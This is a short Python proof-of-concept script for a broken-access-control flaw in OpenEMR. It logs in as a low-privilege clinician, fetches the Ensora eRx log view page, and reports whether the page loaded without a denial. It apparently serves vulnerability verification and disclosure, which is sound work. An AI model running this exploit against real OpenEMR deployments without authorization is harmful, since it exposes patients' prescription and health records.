#!/usr/bin/env python3
"""CVE-2026-34056 — OpenEMR Ensora eRx log view broken access control. Read/confirm-only.
A low-privilege clinician role retrieves interface/logview/erx_logview.php (eRx logs)
instead of an authorization denial. Interface matches run_poc.py."""
import argparse, sys
import requests
requests.packages.urllib3.disable_warnings()

def login(s, base, user, pw, site):
    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={site}",
               data={"new_login_session_management":"1","authProvider":"Default",
                     "authUser":user,"clearPass":pw,"languageChoice":"1"},
               allow_redirects=False, timeout=30, verify=False)
    return r.status_code in (302,303) and "token_main" in r.headers.get("Location","")

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("--target",required=True); ap.add_argument("--user",default="clinician")
    ap.add_argument("--password",default=""); ap.add_argument("--site",default="default")
    ap.add_argument("--probe-file",default="")
    a=ap.parse_args(); base=a.target.rstrip("/"); s=requests.Session()
    if not login(s,base,a.user,a.password,a.site):
        print("[-] Authentication failed",file=sys.stderr); sys.exit(2)
    print(f"[+] Authenticated as low-priv role {a.user}")
    try:
        r=s.get(f"{base}/interface/logview/erx_logview.php",params={"site":a.site},timeout=30,verify=False)
    except requests.RequestException as e:
        print(f"[!] {e}",file=sys.stderr); sys.exit(3)
    body=r.text or ""
    denied=any(m.lower() in body.lower() for m in ["not authorized","access denied","login_screen.php"])
    if r.status_code==200 and "erx" in body.lower() and not denied:
        print(f"[+] CONFIRMED: low-priv role viewed the Ensora eRx log view (HTTP 200, {len(body)}B, eRx content, no denial).")
        sys.exit(0)
    print(f"[-] Not confirmed (HTTP {r.status_code}, denied={denied})."); sys.exit(2)

if __name__=="__main__": main()
